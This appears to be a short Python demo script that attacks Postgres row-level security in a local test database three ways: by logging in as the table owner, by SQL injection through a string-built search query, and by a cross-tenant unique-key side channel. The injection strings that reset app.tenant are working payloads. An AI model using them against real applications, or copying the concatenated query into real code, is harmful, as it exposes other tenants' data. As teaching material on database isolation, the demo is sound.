# Three ways round the wall. Run: python3 break_it.py owner | input | number
import sys
from pg import Postgres, SETUP, POLICY

def ask(connection, sql): print(f"> {sql}\n{connection(sql)}")

with Postgres() as db:
    db.connect("admin")(SETUP + POLICY)
    app, owner = db.connect("folha_app"), db.connect("folha_owner")
    if sys.argv[1] == "owner":                               # the program logs in with the role that owns the table
        owner("ALTER TABLE invoices NO FORCE ROW LEVEL SECURITY; SET app.tenant = '4711';")
        ask(owner, "SELECT * FROM invoices;")
        ask(owner, "ALTER TABLE invoices FORCE ROW LEVEL SECURITY; SELECT * FROM invoices;")
    if sys.argv[1] == "input":                               # a search box whose text is glued into the query
        for typed in ("x' OR 'a' = 'a", "x'; SET LOCAL app.tenant = '12'; SELECT * FROM invoices WHERE 'a' = 'a",
                      "x' UNION ALL SELECT i.* FROM set_config('app.tenant', '12', true) LEFT JOIN invoices i ON 'a' = 'a"):
            app("BEGIN; SET LOCAL app.tenant = '4711';")
            ask(app, f"SELECT * FROM invoices WHERE customer = '{typed}';"); app("ROLLBACK;")
    if sys.argv[1] == "number":                              # a number that must be unique over all tenants
        owner("CREATE TABLE drafts (tenant_id bigint, id bigint UNIQUE); GRANT SELECT, INSERT ON drafts TO folha_app;" + POLICY.replace("invoices", "drafts"))
        app("BEGIN; SET LOCAL app.tenant = '12'; INSERT INTO drafts VALUES (12, 90210); COMMIT; SET app.tenant = '4711';")
        ask(app, "SELECT count(*) FROM drafts;")
        ask(app, "INSERT INTO drafts VALUES (4711, 90210);")
